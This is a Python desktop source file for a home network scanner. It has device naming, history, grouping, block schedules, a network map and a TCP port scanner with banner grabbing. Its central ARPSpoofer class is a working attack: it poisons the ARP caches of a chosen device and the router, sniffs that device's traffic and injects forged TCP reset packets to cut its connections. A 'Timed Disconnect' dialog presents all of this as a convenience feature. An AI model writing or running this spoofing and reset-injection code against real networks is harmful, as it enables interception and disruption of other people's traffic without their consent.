
import tkinter as tk
from tkinter import ttk, scrolledtext, messagebox
import threading, socket, time, ipaddress, json, os, re, csv
import subprocess, platform, concurrent.futures, webbrowser, ctypes
from datetime import datetime
import math

# ── Admin check ─────────────────────────────────────────────
def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin() if platform.system()=="Windows" else os.geteuid()==0
    except: return False

# ── Scapy ────────────────────────────────────────────────────
SCAPY_AVAILABLE = False; SCAPY_ERROR = None
try:
    from scapy.all import ARP, Ether, IP, TCP, AsyncSniffer, srp, sendp, getmacbyip, conf, get_if_list, get_if_hwaddr
    conf.verb = 0; SCAPY_AVAILABLE = True
except ImportError as e: SCAPY_ERROR = f"Not installed: {e}"
except Exception as e:   SCAPY_ERROR = str(e)

NETIFACES_AVAILABLE = False
try: import netifaces; NETIFACES_AVAILABLE = True
except: pass

def norm_mac(mac):
    if not mac or mac == "-": return "-"
    cleaned = re.sub(r'[^0-9A-Fa-f]', '', str(mac))
    if len(cleaned) != 12: return str(mac).strip().upper().replace('-', ':')
    return ':'.join(cleaned[i:i+2] for i in range(0, 12, 2)).upper()

OUI_DB = {
    "00:1E:C2":"Apple","3C:22:FB":"Apple","F0:18:98":"Apple","A4:83:E7":"Apple",
    "00:26:BB":"Apple","7C:D1:C3":"Apple","AC:BC:32":"Apple","28:CF:E9":"Apple",
    "F4:5C:89":"Apple","D0:81:7A":"Apple","8C:85:90":"Apple","BC:52:B7":"Apple",
    "58:6D:8F":"Samsung","00:21:D1":"Samsung","34:23:BA":"Samsung","84:25:DB":"Samsung",
    "AC:5F:3E":"Samsung","CC:07:AB":"Samsung","F4:7B:5E":"Samsung","50:01:BB":"Samsung",
    "64:B4:73":"Xiaomi","98:FA:E3":"Xiaomi","9C:99:A0":"Xiaomi","28:6C:07":"Xiaomi",
    "7C:1D:D9":"Xiaomi","F8:A4:5F":"Xiaomi","50:64:2B":"Xiaomi","04:CF:8C":"Xiaomi",
    "00:E0:FC":"Huawei","04:C0:6F":"Huawei","48:46:FB":"Huawei","70:72:3C":"Huawei",
    "C0:EE:FB":"OnePlus","94:65:2D":"OnePlus","AC:37:43":"OnePlus",
    "54:60:09":"Google","94:EB:2C":"Google","F4:F5:D8":"Google","3C:5A:B4":"Google",
    "34:02:86":"TP-Link","54:C8:0F":"TP-Link","60:E3:27":"TP-Link","50:C7:BF":"TP-Link",
    "B0:BE:76":"TP-Link","98:DA:C4":"TP-Link","78:4F:24":"Router/AP",
    "00:50:56":"VMware","00:0C:29":"VMware","08:00:27":"VirtualBox",
    "DC:A6:32":"Raspberry Pi","B8:27:EB":"Raspberry Pi","E4:5F:01":"Raspberry Pi",
    "00:1B:21":"Intel","3C:97:0E":"Intel","60:FF:9E":"Intel/Realtek","A4:C3:F0":"Intel",
    "00:E0:4C":"Realtek","52:54:00":"QEMU/KVM","00:15:5D":"Hyper-V",
    "30:AE:A4":"Espressif","24:0A:C4":"Espressif","EC:FA:BC":"Espressif",
    "18:B4:30":"Nest","44:65:0D":"Amazon","FC:65:DE":"Amazon","74:C2:46":"Amazon",
    "B0:A7:37":"Roku","D8:31:34":"Roku","00:04:20":"Logitech",
    "2C:F0:5D":"MSI","18:31:BF":"ASUS","04:D4:C4":"ASUS","AC:9E:17":"ASUS",
    "00:14:BF":"Linksys","C0:56:27":"Linksys","20:4E:7F":"Netgear","A4:2B:8C":"Netgear",
    "D4:BE:D9":"Dell","F8:BC:12":"Dell","3C:D9:2B":"HP","94:57:A5":"HP",
    "54:EE:75":"Lenovo","98:FA:9B":"Lenovo","00:D9:D1":"Sony","7C:BB:8A":"Nintendo",
}

BASEDIR = os.path.dirname(os.path.abspath(__file__))

# ══════════════════════════════════════════════════════════════
# THEMES
# ══════════════════════════════════════════════════════════════
THEMES = {
    "dark": {
        "bg":        "#0d1117",
        "bg2":       "#161b22",
        "bg3":       "#21262d",
        "fg":        "#c9d1d9",
        "fg2":       "#8b949e",
        "accent":    "#58a6ff",
        "green":     "#3fb950",
        "red":       "#f85149",
        "yellow":    "#d29922",
        "orange":    "#f0883e",
        "border":    "#30363d",
        "sel":       "#1f6feb",
        "row_on":    "#1a3d1a",
        "row_off":   "#3d1a1a",
        "row_rt":    "#1a2d3d",
        "row_me":    "#2d1a3d",
    },
    "light": {
        "bg":        "#f0f4f8",
        "bg2":       "#ffffff",
        "bg3":       "#e2e8f0",
        "fg":        "#1a202c",
        "fg2":       "#4a5568",
        "accent":    "#2b6cb0",
        "green":     "#276749",
        "red":       "#c53030",
        "yellow":    "#975a16",
        "orange":    "#c05621",
        "border":    "#cbd5e0",
        "sel":       "#bee3f8",
        "row_on":    "#c6f6d5",
        "row_off":   "#fed7d7",
        "row_rt":    "#bee3f8",
        "row_me":    "#e9d8fd",
    }
}

# ══════════════════════════════════════════════════════════════
# DATA MANAGERS
# ══════════════════════════════════════════════════════════════
class DeviceNames:
    def __init__(self):
        self.path = os.path.join(BASEDIR, "device_names.json")
        self.names = {}; self.load()
    def load(self):
        try:
            if os.path.exists(self.path):
                with open(self.path,"r",encoding="utf-8") as f: self.names=json.load(f)
        except: self.names={}
    def save(self):
        try:
            with open(self.path,"w",encoding="utf-8") as f: json.dump(self.names,f,indent=2,ensure_ascii=False)
        except Exception as e: print(f"Name save: {e}")
    def get(self,mac): return self.names.get((mac or "").upper(),"") if mac and mac!="-" else ""
    def set(self,mac,name):
        if not mac or mac=="-": return
        if name: self.names[mac.upper()]=name
        else: self.names.pop(mac.upper(),None)
        self.save()
    def delete(self,mac): self.names.pop((mac or "").upper(),None); self.save()


class DeviceHistory:
    def __init__(self):
        self.path = os.path.join(BASEDIR, "device_history.json")
        self.history = {}; self.load()
    def load(self):
        try:
            if os.path.exists(self.path):
                with open(self.path,"r",encoding="utf-8") as f: self.history=json.load(f)
        except: self.history={}
    def save(self):
        try:
            with open(self.path,"w",encoding="utf-8") as f: json.dump(self.history,f,indent=2,ensure_ascii=False)
        except: pass
    def seen(self,mac,ip,vendor=""):
        if not mac or mac=="-": return
        key=mac.upper(); now=datetime.now().strftime("%Y-%m-%d %H:%M")
        if key not in self.history:
            self.history[key]={"mac":mac,"first_seen":now,"last_seen":now,"ip":ip,"vendor":vendor,"count":1}
        else:
            self.history[key]["last_seen"]=now
            self.history[key]["ip"]=ip
            self.history[key]["count"]=self.history[key].get("count",1)+1
        self.save()
    def get(self,mac): return self.history.get((mac or "").upper(),{})


# ══════════════════════════════════════════════════════════════
# DIALOGS
# ══════════════════════════════════════════════════════════════
class RenameDialog(tk.Toplevel):
    def __init__(self, parent, ip, mac, current, th):
        super().__init__(parent); self.result=None
        self.title("✏️ Name Device"); self.geometry("380x215")
        self.configure(bg=th["bg"]); self.resizable(False,False)
        self.transient(parent); self.grab_set()
        tk.Label(self,text="✏️ SET DEVICE NAME",font=("Segoe UI",13,"bold"),bg=th["bg"],fg=th["accent"]).pack(pady=(18,4))
        tk.Label(self,text=f"{ip}   |   {mac}",font=("Consolas",9),bg=th["bg"],fg=th["fg2"]).pack()
        ef=tk.Frame(self,bg=th["bg"]); ef.pack(pady=14,padx=30,fill=tk.X)
        tk.Label(ef,text="Name:",font=("Segoe UI",10),bg=th["bg"],fg=th["fg"]).pack(anchor="w")
        self.entry=tk.Entry(ef,font=("Segoe UI",12),bg=th["bg2"],fg=th["fg"],insertbackground=th["accent"],relief=tk.FLAT,bd=4)
        self.entry.pack(fill=tk.X,ipady=5); self.entry.insert(0,current)
        self.entry.select_range(0,tk.END); self.entry.focus_force()
        self.entry.bind("<Return>",lambda e:self._ok()); self.entry.bind("<Escape>",lambda e:self.destroy())
        bf=tk.Frame(self,bg=th["bg"]); bf.pack(pady=6)
        for txt,cmd,bg in [("💾 Save",self._ok,th["green"]),("🗑 Clear",self._clr,th["fg2"]),("Cancel",self.destroy,th["bg3"])]:
            tk.Button(bf,text=txt,font=("Segoe UI",10,"bold" if txt=="💾 Save" else "normal"),bg=bg,fg="white",relief=tk.FLAT,width=9,command=cmd).pack(side=tk.LEFT,padx=4)
    def _ok(self): self.result=self.entry.get().strip(); self.destroy()
    def _clr(self): self.result=""; self.destroy()


class TimedDisconnectDialog(tk.Toplevel):
    def __init__(self, parent, label, th):
        super().__init__(parent); self.result_hours=None
        self.title("⛔ Timed Disconnect"); self.geometry("390x315")
        self.configure(bg=th["bg"]); self.resizable(False,False)
        self.transient(parent); self.grab_set()
        tk.Label(self,text="⛔  TIMED DISCONNECT",font=("Segoe UI",14,"bold"),bg=th["bg"],fg=th["red"]).pack(pady=(18,2))
        tk.Label(self,text=f"Device:  {label}",font=("Consolas",10),bg=th["bg"],fg=th["fg2"]).pack(pady=2)
        tk.Frame(self,bg=th["border"],height=1).pack(fill=tk.X,padx=20,pady=10)
        frame=tk.Frame(self,bg=th["bg"]); frame.pack(pady=4,fill=tk.X,padx=30)
        tk.Label(frame,text="Disconnect duration (hours):",font=("Segoe UI",10),bg=th["bg"],fg=th["fg"]).pack(anchor="w")
        row=tk.Frame(frame,bg=th["bg"]); row.pack(fill=tk.X,pady=10)
        self.hv=tk.IntVar(value=1)
        self.hlbl=tk.Label(row,text="1 hour",font=("Consolas",16,"bold"),bg=th["bg"],fg=th["red"],width=9)
        self.hlbl.pack(side=tk.RIGHT)
        ttk.Scale(row,from_=1,to=12,orient=tk.HORIZONTAL,variable=self.hv,command=self._slide).pack(side=tk.LEFT,fill=tk.X,expand=True)
        qf=tk.Frame(frame,bg=th["bg"]); qf.pack(fill=tk.X,pady=4)
        tk.Label(qf,text="Quick:",font=("Segoe UI",9),bg=th["bg"],fg=th["fg2"]).pack(side=tk.LEFT)
        for h in [1,2,3,4,6,8,12]:
            tk.Button(qf,text=f"{h}h",font=("Segoe UI",9),bg=th["bg3"],fg=th["fg"],relief=tk.FLAT,width=3,command=lambda v=h:self._set(v)).pack(side=tk.LEFT,padx=2)
        self.info=tk.Label(self,text="",font=("Segoe UI",10),bg=th["bg"],fg=th["yellow"])
        self.info.pack(pady=8)
        bf=tk.Frame(self,bg=th["bg"]); bf.pack(pady=8)
        tk.Button(bf,text="⛔  Start Disconnect",font=("Segoe UI",11,"bold"),bg=th["red"],fg="white",relief=tk.FLAT,width=18,command=self._ok).pack(side=tk.LEFT,padx=8)
        tk.Button(bf,text="Cancel",font=("Segoe UI",11),bg=th["bg3"],fg=th["fg"],relief=tk.FLAT,width=8,command=self.destroy).pack(side=tk.LEFT,padx=6)
        self._upd(); self.focus_force()
    def _slide(self,v): self.hv.set(round(float(v))); self._upd()
    def _set(self,h): self.hv.set(h); self._upd()
    def _upd(self):
        h=self.hv.get(); s="s" if h>1 else ""
        self.hlbl.config(text=f"{h} hour{s}"); self.info.config(text=f"⏱  Auto-reconnect after {h} hour{s}")
    def _ok(self): self.result_hours=self.hv.get(); self.destroy()


# ══════════════════════════════════════════════════════════════
# ARP SPOOFER
# ══════════════════════════════════════════════════════════════
class ARPSpoofer:
    def __init__(self, gw_ip, gw_mac, my_mac=None, iface=None):
        self.gw_ip = gw_ip
        self.gw_mac = norm_mac(gw_mac) if gw_mac else None
        self.iface = iface or (conf.iface if SCAPY_AVAILABLE else None)
        self.my_mac = norm_mac(my_mac) if my_mac else self._mymac()
        self.targets = {}
        self._timers = {}
        self._events = {}
        self._sock = None
        self._sock_lock = threading.Lock()
        self._sniffer = None
        self._sniffer_lock = threading.Lock()

    def _mymac(self):
        try:
            if SCAPY_AVAILABLE:
                m = get_if_hwaddr(self.iface or conf.iface)
                if m and m != "00:00:00:00:00:00":
                    return norm_mac(m)
        except: pass
        return "00:00:00:00:00:00"

    def _get_sock(self):
        with self._sock_lock:
            if self._sock is None:
                self._sock = conf.L2socket(iface=self.iface)
            return self._sock

    def _close_sock(self):
        with self._sock_lock:
            if self._sock is not None:
                try: self._sock.close()
                except: pass
                self._sock = None

    def _send_pkts(self, pkts):
        try:
            sock = self._get_sock()
            with self._sock_lock:
                for p in pkts:
                    sock.send(p)
        except Exception:
            self._close_sock()
            sendp(pkts, iface=self.iface, verbose=0)

    def _build_pkts(self, tip, tmac):
        pkt_to_target = Ether(dst=tmac, src=self.my_mac) / ARP(
            op=2, pdst=tip, hwdst=tmac, psrc=self.gw_ip, hwsrc=self.my_mac
        )
        pkt_to_gw = Ether(dst=self.gw_mac, src=self.my_mac) / ARP(
            op=2, pdst=self.gw_ip, hwdst=self.gw_mac, psrc=tip, hwsrc=self.my_mac
        )
        pkt_grat_target = Ether(dst=tmac, src=self.my_mac) / ARP(
            op=1, pdst=self.gw_ip, hwdst="00:00:00:00:00:00", psrc=self.gw_ip, hwsrc=self.my_mac
        )
        pkt_grat_gw = Ether(dst=self.gw_mac, src=self.my_mac) / ARP(
            op=1, pdst=tip, hwdst="00:00:00:00:00:00", psrc=tip, hwsrc=self.my_mac
        )
        return pkt_to_target, pkt_to_gw, pkt_grat_target, pkt_grat_gw

    def _on_pkt(self, pkt):
        try:
            if pkt.haslayer(ARP):
                arp = pkt[ARP]
                if arp.op == 1:
                    # Target asking who-has gateway -> immediately poison target
                    t = self.targets.get(arp.psrc)
                    if t and t.get('active') and arp.pdst == self.gw_ip:
                        pkts = t.get('pkts')
                        if pkts:
                            self._send_pkts([pkts[0], pkts[2]])
                            t['packets'] += 2
                    # Gateway asking who-has target -> immediately poison gateway
                    elif arp.psrc == self.gw_ip:
                        t = self.targets.get(arp.pdst)
                        if t and t.get('active'):
                            pkts = t.get('pkts')
                            if pkts:
                                self._send_pkts([pkts[1], pkts[3]])
                                t['packets'] += 2
            elif pkt.haslayer(IP) and pkt.haslayer(TCP):
                ip_l = pkt[IP]
                t = self.targets.get(ip_l.src)
                if t and t.get('active') and norm_mac(pkt[Ether].dst) == self.my_mac:
                    tcp_l = pkt[TCP]
                    # Kill active non-RST/FIN TCP connections immediately
                    if not (tcp_l.flags & 0x05):
                        payload_len = len(tcp_l.payload) if tcp_l.payload else 0
                        rst = Ether(dst=t['mac'], src=self.my_mac) / IP(
                            src=ip_l.dst, dst=ip_l.src
                        ) / TCP(
                            sport=tcp_l.dport, dport=tcp_l.sport,
                            seq=tcp_l.ack, ack=tcp_l.seq + max(1, payload_len),
                            flags="RA"
                        )
                        self._send_pkts([rst])
        except Exception:
            pass

    def _start_sniffer(self):
        with self._sniffer_lock:
            if self._sniffer is not None:
                return
            try:
                self._sniffer = AsyncSniffer(
                    iface=self.iface, filter="arp or tcp",
                    store=False, prn=self._on_pkt
                )
                self._sniffer.start()
            except Exception:
                self._sniffer = None

    def _stop_sniffer(self):
        with self._sniffer_lock:
            if self._sniffer is not None:
                try: self._sniffer.stop()
                except: pass
                self._sniffer = None

    def start_attack(self, tip, tmac, cb=None, hours=None, rcb=None, err_cb=None):
        tmac = norm_mac(tmac)
        if not self.gw_ip or not self.gw_mac or self.gw_mac == "-":
            if err_cb: err_cb(tip, "Router MAC unknown — scan first")
            return False
        if not self.my_mac or self.my_mac == "00:00:00:00:00:00" or self.my_mac == "-":
            self.my_mac = self._mymac()
        if not tmac or tmac == "-":
            if err_cb: err_cb(tip, f"Target MAC unknown for {tip}")
            return False
        if tip in self.targets and self.targets[tip].get('active'):
            return False

        stop_ev = threading.Event()
        self._events[tip] = stop_ev
        pkts = list(self._build_pkts(tip, tmac))
        self.targets[tip] = {
            'mac': tmac, 'active': True, 'packets': 0,
            'start': time.time(), 'hours': hours, 'pkts': pkts
        }
        self._start_sniffer()

        def spoof():
            try:
                # Initial rapid burst for instant poisoning
                for _ in range(8):
                    if stop_ev.is_set(): break
                    self._send_pkts(pkts)
                    self.targets[tip]['packets'] += len(pkts)
                    stop_ev.wait(0.02)
                if cb and self.targets.get(tip, {}).get('active'):
                    cb(tip, self.targets[tip]['packets'])

                last_cb = self.targets[tip]['packets']
                while self.targets.get(tip, {}).get('active') and not stop_ev.is_set():
                    self._send_pkts(pkts)
                    self.targets[tip]['packets'] += len(pkts)
                    if cb and (self.targets[tip]['packets'] - last_cb) >= 40:
                        last_cb = self.targets[tip]['packets']
                        cb(tip, last_cb)
                    stop_ev.wait(0.15)
            except Exception as e:
                if tip in self.targets:
                    self.targets[tip]['active'] = False
                if err_cb:
                    err_cb(tip, str(e))
            finally:
                self._restore(tip, tmac)
                if not any(v.get('active') for v in self.targets.values()):
                    self._stop_sniffer()

        threading.Thread(target=spoof, daemon=True).start()
        if hours and hours > 0:
            def _auto():
                self.stop(tip)
                if rcb: rcb(tip)
            t = threading.Timer(hours * 3600, _auto)
            t.daemon = True; t.start()
            self._timers[tip] = t
        return True

    def stop(self, tip):
        if tip in self.targets: self.targets[tip]['active'] = False
        if tip in self._events: self._events[tip].set()
        if tip in self._timers:
            self._timers[tip].cancel(); del self._timers[tip]
        if not any(v.get('active') for v in self.targets.values()):
            self._stop_sniffer()

    def _restore(self, tip, tmac):
        try:
            r_target = Ether(dst=tmac, src=self.gw_mac) / ARP(
                op=2, pdst=tip, hwdst=tmac, psrc=self.gw_ip, hwsrc=self.gw_mac
            )
            r_gw = Ether(dst=self.gw_mac, src=tmac) / ARP(
                op=2, pdst=self.gw_ip, hwdst=self.gw_mac, psrc=tip, hwsrc=tmac
            )
            self._send_pkts([r_target, r_gw] * 5)
        except Exception as e:
            print(f"Restore: {e}")

    def stop_all(self):
        for ip in list(self.targets): self.stop(ip)
        self._stop_sniffer()
        self._close_sock()

    def is_atk(self, ip): return self.targets.get(ip, {}).get('active', False)
    def eta(self, ip):
        t = self.targets.get(ip, {}); h = t.get('hours'); s = t.get('start')
        return max(0, h * 3600 - (time.time() - s)) if h and s and t.get('active') else None


# ══════════════════════════════════════════════════════════════
# NETWORK MAP WINDOW
# ══════════════════════════════════════════════════════════════
class NetworkMapWindow(tk.Toplevel):
    def __init__(self, parent, devices, router_ip, my_ip, names, th):
        super().__init__(parent)
        self.title("🗺️ Network Map"); self.geometry("900x620")
        self.configure(bg=th["bg"]); self.th=th
        self.devices=devices; self.router_ip=router_ip; self.my_ip=my_ip; self.names=names

        tk.Label(self,text="🗺️  NETWORK MAP",font=("Segoe UI",16,"bold"),bg=th["bg"],fg=th["accent"]).pack(pady=10)
        tk.Label(self,text="Devices connected to your router",font=("Segoe UI",9),bg=th["bg"],fg=th["fg2"]).pack()

        self.canvas=tk.Canvas(self,bg=th["bg2"],highlightthickness=0)
        self.canvas.pack(fill=tk.BOTH,expand=True,padx=15,pady=10)
        self.after(100,self._draw)

    def _draw(self):
        c=self.canvas; c.delete("all")
        W=c.winfo_width(); H=c.winfo_height()
        if W<50: W=870; H=500
        cx,cy=W//2,H//2
        th=self.th

        # Draw router in center
        self._node(cx,cy,"🔷",self.router_ip,"Router",th["accent"],r=38)

        devlist=[d for ip,d in self.devices.items() if ip!=self.router_ip]
        n=len(devlist)
        if n==0: return

        radius=min(cx-60,cy-60,220)
        for i,dev in enumerate(devlist):
            angle=2*math.pi*i/n - math.pi/2
            x=cx+int(radius*math.cos(angle))
            y=cy+int(radius*math.sin(angle))
            ip=dev['ip']
            name=self.names.get(dev.get('mac','')) or dev.get('vendor','?') or ip.split('.')[-1]
            is_me=ip==self.my_ip

            # Line from router to device
            color=th["green"] if not is_me else th["accent"]
            c.create_line(cx,cy,x,y,fill=color,width=2,dash=(6,3))

            icon="🟣" if is_me else "📱"
            self._node(x,y,icon,ip,name[:12],color,r=28)

    def _node(self,x,y,icon,ip,label,color,r=30):
        c=self.canvas; th=self.th
        c.create_oval(x-r,y-r,x+r,y+r,fill=th["bg"],outline=color,width=2)
        c.create_text(x,y-6,text=icon,font=("Segoe UI",14),fill=color)
        c.create_text(x,y+r+10,text=label,font=("Segoe UI",8,"bold"),fill=th["fg"])
        c.create_text(x,y+r+22,text=ip,font=("Consolas",7),fill=th["fg2"])


# ══════════════════════════════════════════════════════════════
# HISTORY WINDOW
# ══════════════════════════════════════════════════════════════
class HistoryWindow(tk.Toplevel):
    def __init__(self, parent, history_db, names, th):
        super().__init__(parent)
        self.title("📂 Device History"); self.geometry("820x500")
        self.configure(bg=th["bg"])
        tk.Label(self,text="📂  DEVICE HISTORY",font=("Segoe UI",15,"bold"),bg=th["bg"],fg=th["accent"]).pack(pady=10)
        tk.Label(self,text="All devices ever seen on this network",font=("Segoe UI",9),bg=th["bg"],fg=th["fg2"]).pack()

        style=ttk.Style()
        style.configure("H.Treeview",background=th["bg2"],foreground=th["fg"],fieldbackground=th["bg2"],font=("Consolas",9),rowheight=26)
        style.configure("H.Treeview.Heading",background=th["bg3"],foreground=th["accent"],font=("Segoe UI",9,"bold"))

        cols=("Name","MAC","IP","Vendor","First Seen","Last Seen","Times")
        f=tk.Frame(self,bg=th["bg"]); f.pack(fill=tk.BOTH,expand=True,padx=10,pady=8)
        tree=ttk.Treeview(f,columns=cols,show="headings",style="H.Treeview")
        ws={"Name":120,"MAC":145,"IP":110,"Vendor":100,"First Seen":140,"Last Seen":140,"Times":55}
        for col in cols:
            tree.heading(col,text=col)
            tree.column(col,width=ws.get(col,100))
        sb=ttk.Scrollbar(f,orient=tk.VERTICAL,command=tree.yview)
        tree.configure(yscrollcommand=sb.set)
        tree.pack(side=tk.LEFT,fill=tk.BOTH,expand=True); sb.pack(side=tk.RIGHT,fill=tk.Y)

        for mac,d in sorted(history_db.history.items(),key=lambda x:x[1].get('last_seen',''),reverse=True):
            nm=names.get(mac) or "-"
            tree.insert("",tk.END,values=(nm,d.get('mac','-'),d.get('ip','-'),d.get('vendor','-'),
                d.get('first_seen','-'),d.get('last_seen','-'),d.get('count',1)))

        bf=tk.Frame(self,bg=th["bg"]); bf.pack(pady=8)
        tk.Label(bf,text=f"Total unique devices seen: {len(history_db.history)}",
                 font=("Segoe UI",10),bg=th["bg"],fg=th["fg2"]).pack()


# ══════════════════════════════════════════════════════════════
# NEW FEATURES MODULE — appended to network_scanner_v2.py
# ══════════════════════════════════════════════════════════════
# 🔒 Port Scanner
# 📊 Speed Test
# 📅 Block Schedule
# 💬 Device Chat
# 📸 Web Preview (Screenshot)
# 🧠 Device Grouping
# ══════════════════════════════════════════════════════════════

import urllib.request
import urllib.error
import urllib.parse
import http.client
import select

# ══════════════════════════════════════════════════════════════
# GROUP MANAGER
# ══════════════════════════════════════════════════════════════
class GroupManager:
    GROUPS = ["Family", "Guest", "Work", "Kids", "IoT", "Unknown"]
    COLORS = {
        "Family": "#1a5276", "Guest": "#1e8449", "Work": "#6c3483",
        "Kids":   "#922b21", "IoT":   "#7d6608", "Unknown": "#424949"
    }

    def __init__(self):
        self.path = os.path.join(BASEDIR, "device_groups.json")
        self.groups = {}
        self.load()

    def load(self):
        try:
            if os.path.exists(self.path):
                with open(self.path, "r", encoding="utf-8") as f:
                    self.groups = json.load(f)
        except:
            self.groups = {}

    def save(self):
        try:
            with open(self.path, "w", encoding="utf-8") as f:
                json.dump(self.groups, f, indent=2)
        except Exception as e:
            print(f"Group save: {e}")

    def get(self, mac):
        return self.groups.get((mac or "").upper(), "Unknown")

    def set(self, mac, group):
        if mac and mac != "-":
            self.groups[mac.upper()] = group
            self.save()

    def get_color(self, mac):
        return self.COLORS.get(self.get(mac), "#424949")


# ══════════════════════════════════════════════════════════════
# SCHEDULE MANAGER
# ══════════════════════════════════════════════════════════════
class ScheduleManager:
    def __init__(self):
        self.path = os.path.join(BASEDIR, "block_schedules.json")
        self.schedules = {}
        self.load()

    def load(self):
        try:
            if os.path.exists(self.path):
                with open(self.path, "r", encoding="utf-8") as f:
                    self.schedules = json.load(f)
        except:
            self.schedules = {}

    def save(self):
        try:
            with open(self.path, "w", encoding="utf-8") as f:
                json.dump(self.schedules, f, indent=2)
        except:
            pass

    def set_schedule(self, mac, ip, name, start_h, start_m, end_h, end_m, days):
        """days: list of 0-6 (Mon-Sun)"""
        key = (mac or ip).upper()
        self.schedules[key] = {
            "mac": mac, "ip": ip, "name": name,
            "start": f"{start_h:02d}:{start_m:02d}",
            "end":   f"{end_h:02d}:{end_m:02d}",
            "days":  days, "enabled": True
        }
        self.save()

    def remove(self, mac):
        self.schedules.pop((mac or "").upper(), None)
        self.save()

    def get_active_now(self):
        """Return list of MAC/IP that should be blocked right now"""
        now = datetime.now()
        cur_day = now.weekday()  # 0=Mon
        cur_time = now.hour * 60 + now.minute
        active = []
        for key, s in self.schedules.items():
            if not s.get("enabled"):
                continue
            if cur_day not in s.get("days", list(range(7))):
                continue
            sh, sm = map(int, s["start"].split(":"))
            eh, em = map(int, s["end"].split(":"))
            st = sh * 60 + sm
            et = eh * 60 + em
            # Handle overnight schedules
            if st <= et:
                if st <= cur_time < et:
                    active.append(s)
            else:  # overnight e.g. 22:00 - 06:00
                if cur_time >= st or cur_time < et:
                    active.append(s)
        return active

    def get_all(self):
        return list(self.schedules.values())


# ══════════════════════════════════════════════════════════════
# PORT SCANNER WINDOW
# ══════════════════════════════════════════════════════════════
class PortScannerWindow(tk.Toplevel):
    COMMON_PORTS = {
        21: "FTP", 22: "SSH", 23: "Telnet", 25: "SMTP", 53: "DNS",
        80: "HTTP", 110: "POP3", 143: "IMAP", 443: "HTTPS", 445: "SMB",
        3306: "MySQL", 3389: "RDP", 5900: "VNC", 8080: "HTTP-Alt",
        8443: "HTTPS-Alt", 554: "RTSP", 1433: "MSSQL", 27017: "MongoDB",
        6379: "Redis", 5432: "PostgreSQL", 8888: "Jupyter", 9200: "Elasticsearch"
    }

    def __init__(self, parent, ip, name, th):
        super().__init__(parent)
        self.title(f"🔒 Port Scanner — {name or ip}")
        self.geometry("560x580")
        self.configure(bg=th["bg"])
        self.ip = ip
        self.th = th
        self.scanning = False
        self._build(name)

    def _build(self, name):
        th = self.th
        tk.Label(self, text="🔒  PORT SCANNER", font=("Segoe UI", 15, "bold"),
                 bg=th["bg"], fg=th["accent"]).pack(pady=(16, 2))
        tk.Label(self, text=f"Target: {name or self.ip}  ({self.ip})",
                 font=("Consolas", 10), bg=th["bg"], fg=th["fg2"]).pack()

        opt = tk.Frame(self, bg=th["bg"])
        opt.pack(pady=10, padx=20, fill=tk.X)
        tk.Label(opt, text="Scan:", font=("Segoe UI", 10), bg=th["bg"], fg=th["fg"]).pack(side=tk.LEFT)
        self.mode = tk.StringVar(value="common")
        for txt, val in [("Common Ports", "common"), ("1-1024", "low"), ("1-65535", "full")]:
            tk.Radiobutton(opt, text=txt, variable=self.mode, value=val,
                           font=("Segoe UI", 9), bg=th["bg"], fg=th["fg"],
                           selectcolor=th["bg3"], activebackground=th["bg"]).pack(side=tk.LEFT, padx=8)

        self.scan_btn = tk.Button(self, text="▶  Start Scan", font=("Segoe UI", 11, "bold"),
                                   bg=th["green"], fg="white", relief=tk.FLAT, width=14,
                                   command=self._start)
        self.scan_btn.pack(pady=6)

        self.progress = tk.Label(self, text="", font=("Segoe UI", 9),
                                  bg=th["bg"], fg=th["fg2"])
        self.progress.pack()

        style = ttk.Style()
        style.configure("P.Treeview", background=th["bg2"], foreground=th["fg"],
                        fieldbackground=th["bg2"], font=("Consolas", 10), rowheight=26)
        style.configure("P.Treeview.Heading", background=th["bg3"],
                        foreground=th["accent"], font=("Segoe UI", 9, "bold"))

        f = tk.Frame(self, bg=th["bg"])
        f.pack(fill=tk.BOTH, expand=True, padx=12, pady=6)
        cols = ("Port", "Status", "Service", "Info")
        self.tree = ttk.Treeview(f, columns=cols, show="headings", style="P.Treeview")
        for col, w in [("Port", 70), ("Status", 80), ("Service", 110), ("Info", 240)]:
            self.tree.heading(col, text=col)
            self.tree.column(col, width=w)
        sb = ttk.Scrollbar(f, orient=tk.VERTICAL, command=self.tree.yview)
        self.tree.configure(yscrollcommand=sb.set)
        self.tree.pack(side=tk.LEFT, fill=tk.BOTH, expand=True)
        sb.pack(side=tk.RIGHT, fill=tk.Y)
        self.tree.tag_configure("open", background=th["row_on"])
        self.tree.tag_configure("closed", background=th["bg"])

        self.result_lbl = tk.Label(self, text="", font=("Segoe UI", 10, "bold"),
                                    bg=th["bg"], fg=th["green"])
        self.result_lbl.pack(pady=6)

    def _start(self):
        if self.scanning:
            return
        for item in self.tree.get_children():
            self.tree.delete(item)
        self.result_lbl.config(text="")
        mode = self.mode.get()
        if mode == "common":
            ports = list(self.COMMON_PORTS.keys())
        elif mode == "low":
            ports = list(range(1, 1025))
        else:
            ports = list(range(1, 65536))

        self.scanning = True
        self.scan_btn.config(state=tk.DISABLED, text="⏳ Scanning...")
        threading.Thread(target=self._scan, args=(ports,), daemon=True).start()

    def _scan(self, ports):
        open_ports = []
        total = len(ports)

        def check(port):
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(0.4)
                r = s.connect_ex((self.ip, port))
                s.close()
                return port, r == 0
            except:
                return port, False

        done = 0
        with concurrent.futures.ThreadPoolExecutor(max_workers=200) as ex:
            futs = {ex.submit(check, p): p for p in ports}
            for f in concurrent.futures.as_completed(futs):
                port, is_open = f.result()
                done += 1
                if done % 100 == 0 or done == total:
                    self.progress.config(text=f"Scanning... {done}/{total} ({len(open_ports)} open)")
                if is_open:
                    open_ports.append(port)
                    svc = self.COMMON_PORTS.get(port, "Unknown")
                    banner = self._grab_banner(port)
                    self.after(0, lambda p=port, s=svc, b=banner:
                               self.tree.insert("", tk.END,
                                                values=(p, "✅ OPEN", s, b),
                                                tags=("open",)))

        self.scanning = False
        self.scan_btn.config(state=tk.NORMAL, text="▶  Start Scan")
        self.progress.config(text=f"Done — {done} ports scanned")
        self.result_lbl.config(text=f"🔓 {len(open_ports)} open port(s) found" if open_ports
                                else "🔒 No open ports found")

    def _grab_banner(self, port):
        try:
            s = socket.socket()
            s.settimeout(0.8)
            s.connect((self.ip, port))
            if port in (80, 8080, 8443, 443):
                s.send(b"HEAD / HTTP/1.0\r\nHost: " + self.ip.encode() + b"\r\n\r\n")
            banner = s.recv(256).decode("utf-8", "ignore").strip().split("\n")[0][:80]
            s.close()
            return banner
        except:
            return ""


